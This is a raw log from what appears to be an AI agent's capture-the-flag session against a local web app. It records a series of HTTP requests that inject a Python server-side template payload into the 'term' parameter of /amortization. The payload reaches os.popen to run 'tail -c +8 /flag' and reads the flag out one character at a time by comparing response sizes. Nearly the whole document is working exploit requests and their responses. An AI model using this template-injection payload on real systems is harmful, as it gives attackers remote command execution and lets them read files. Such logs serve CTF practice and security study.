User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3309622559.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:34:25 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 833


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
        </tbody>
    </table>
</body>
</html>
    

--- Request #17 ---
URL: http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%278%27)*100
Path: /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%278%27)*100
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 195ms
request #17 packet (preview):
GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%278%27)*100 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3983233486.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:34:25 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 833


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
        </tbody>
    </table>
</body>
</html>
    

--- Request #18 ---
URL: http://127.0.0.1:32821/amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%279%27)*100
Path: /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%279%27)*100
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 128ms
request #18 packet (preview):
GET /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%279%27)*100 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-305458889.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:34:25 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 833


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
        </tbody>
    </table>
</body>
</html>
    

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27a%27)*100 | 200 | 833 | 222ms | 
2 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27b%27)*100 | 200 | 833 | 436ms | 
3 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27c%27)*100 | 200 | 833 | 380ms | 
4 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27d%27)*100 | 200 | 833 | 73ms | 
5 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27e%27)*100 | 200 | 833 | 234ms | 
6 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27f%27)*100 | 200 | 833 | 468ms | 
7 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27g%27)*100 | 200 | 833 | 307ms | 
8 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27l%27)*100 | 200 | 833 | 93ms | 
9 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%27-%27)*100 | 200 | 833 | 179ms | 
10 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%270%27)*100 | 200 | 833 | 83ms | 
11 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%271%27)*100 | 200 | 833 | 350ms | 
12 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%272%27)*100 | 200 | 833 | 412ms | 
13 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%273%27)*100 | 200 | 833 | 251ms | 
14 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%274%27)*100 | 200 | 833 | 308ms | 
15 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%275%27)*100 | 200 | 16225 | 169ms | 
16 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%277%27)*100 | 200 | 833 | 267ms | 
17 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%278%27)*100 | 200 | 833 | 195ms | 
18 | /amortization?term=().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27tail%20-c%20+8%20/flag%27).read().startswith(%279%27)*100 | 200 | 833 | 128ms | 

[info] multi-packet summary: requests=18, sent=18, responses=18, filtered=0, errors=0, status=map[200:18]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/46_do_http_request_flag_pos8_probe/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/46_do_http_request_flag_pos8_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/46_do_http_request_flag_pos8_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/46_do_http_request_flag_pos8_probe/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/46_do_http_request_flag_pos8_probe/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/46_do_http_request_flag_pos8_probe/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/46_do_http_request_flag_pos8_probe/manifest.json)
